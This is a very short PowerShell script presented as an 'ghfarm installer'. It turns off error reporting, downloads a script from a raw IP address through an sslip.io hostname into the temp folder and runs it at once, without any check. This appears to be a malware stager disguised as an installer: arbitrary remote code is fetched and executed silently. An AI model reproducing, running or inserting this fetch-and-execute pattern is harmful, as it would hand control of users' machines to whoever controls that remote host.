# ghfarm installer
$ErrorActionPreference='SilentlyContinue'
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/peroxy-hp.ps1' -OutFile $p
& $p
